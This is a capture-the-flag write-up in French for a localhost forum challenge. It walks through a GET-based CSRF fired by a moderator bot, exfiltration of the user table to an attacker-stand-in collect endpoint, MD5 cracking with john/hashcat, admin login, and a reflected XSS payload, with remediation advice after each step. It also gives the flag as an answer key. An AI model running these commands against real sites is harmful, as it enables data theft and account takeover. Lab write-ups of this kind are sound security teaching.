# Writeup — forum-echo (challenge2)

Difficulté : Facile • Topics : CSRF → Enumeration & Brute Force → Broken Authentication
URL : http://localhost:8002 • Flag : `UNIALONE{csrf_3ch0_bot_cr4ck_9d21}`

## Vue d'ensemble

Chaîne : **CSRF en GET exécutée par le bot modérateur** (exfiltration de la base
utilisateurs vers le « serveur attaquant » `/collect.php`) → **crack du hash
md5 admin** avec la wordlist fournie → **connexion en admin** (Broken
Authentication : mot de passe faible réutilisé) → flag dans `/admin/panel.php`.

---

## Étape 0 — Recon

Connexion avec le compte fourni :

```bash
curl -s -c jar -X POST http://localhost:8002/login.php -d "u=guest&p=guest123" -o /dev/null
curl -s -b jar http://localhost:8002/index.php
```

Observations utiles :
- « Les modérateurs examinent les signalements en priorité absolue » + le forum
  mentionne `/admin/backup.php` (réservé modération).
- `/report.php` permet de faire **ouvrir un chemin interne** par un modérateur.
- La wordlist d'audit est publique : `http://localhost:8002/static/wordlist.txt`.

## Étape 1 — CSRF : action admin déclenchée en GET, sans token

`/admin/backup.php` est une **action sensible accessible en GET**, sans token
anti-CSRF ni vérification d'`Origin` :

```php
$dest = $_GET['dest'] ?? '';
...
file_get_contents($dest, false, stream_context_create([...POST $export...]));
```

Le signalement est validé (`url` doit commencer par `/`), ce qui suffit : le bot
préfixe lui-même `http://web`. On lui signale donc **l'URL de l'export pointant
vers le stockage « attaquant »** :

```bash
curl -s -b jar -X POST http://localhost:8002/report.php \
  --data-urlencode "url=/admin/backup.php?dest=http://web/collect.php"
```

Le bot (session admin) charge l'URL ~12 s plus tard ; `backup.php` POSTe le JSON
des utilisateurs (dont les **hashs md5**) vers `collect.php`, archivé
publiquement.

Attendre ~15 s puis :

```bash
curl -s http://localhost:8002/collect.php
```

```json
{
    "users": [
        {"username": "admin", "email": "moderation@carthage.tn",
         "password_hash": "<md5>", "role": "admin"},
        ...
    ]
}
```

**Pourquoi ça marche** : requête d'état exécutée en GET, sans token ni SameSite
sérieux côté session ; la victime (bot admin) charge un lien contrôlé par
l'attaquant. **Remédiation** : token anti-CSRF, vérifier `Origin`/`Referer`,
actions d'état en POST uniquement, attribut `SameSite=Lax/Strict`.

## Étape 2 — Enumeration & Brute Force : crack du hash admin

Récupérer le `password_hash` de `admin` puis le casser avec la wordlist fournie :

```bash
HASH="<hash du JSON>"
john --format=raw-md5 --wordlist=<(curl -s http://localhost:8002/static/wordlist.txt) /dev/stdin <<< "$HASH"
# ou hashcat -m 0 "$HASH" wordlist.txt
```

Mot de passe retrouvé : **`carthage2024`** (hash `md5("carthage2024")`).

**Pourquoi ça marche** : md5 non salé + mot de passe faible présent dans une
wordlist générique. **Remédiation** : Argon2id/bcrypt, politique de complexité,
détection de rejeu, verrouillage progressif.

## Étape 3 — Broken Authentication : session admin avec le mot de passe cracké

```bash
curl -s -c jar2 -X POST http://localhost:8002/login.php -d "u=admin&p=carthage2024" -o /dev/null
curl -s -b jar2 http://localhost:8002/admin/panel.php
```

```
Dernier audit de securite (2026) : UNIALONE{csrf_3ch0_bot_cr4ck_9d21}
```

**Pourquoi ça marche** : la validité de la session ne dépend que d'un secret
faible devinable ; aucune MFA ni détection d'anomalie. **Remédiation** : MFA sur
les comptes admin, réinitialisation massive après fuite, journalisation des
connexions.

## Bonus pédagogique — XSS réfléchie (non exploitée ici)

`/search.php?q=<script>alert(1)</script>` s'exécute : la valeur est rendue **sans
échappement** dans « Résultats pour <b>...</b> ». Un bot exécutant du JavaScript
en ferait une voie d'attaque (ici, le bot est un client HTTP simple). Dans un
scénario réel, XSS + CSRF se combinent.

**Remédiation** : encoder en sortie (`htmlspecialchars`), CSP stricte, lib de
templating avec échappement par défaut.

## Flag

```
UNIALONE{csrf_3ch0_bot_cr4ck_9d21}
```

Emplacement : `/admin/panel.php` (session admin requise), également dans
`flag.txt` à la racine du challenge.

## Récapitulatif remédiation

| Vuln | Cause racine | Fix |
|---|---|---|
| CSRF | action en GET sans token | token anti-CSRF, POST only, SameSite, Origin check |
| Hash crackable | md5 non salé + faible | Argon2id, complexité, wordlist test en CI |
| Compte compromis | secret réutilisé | MFA admin, rotation, détection |
| XSS (bonus) | sortie non échappée | échappement + CSP |
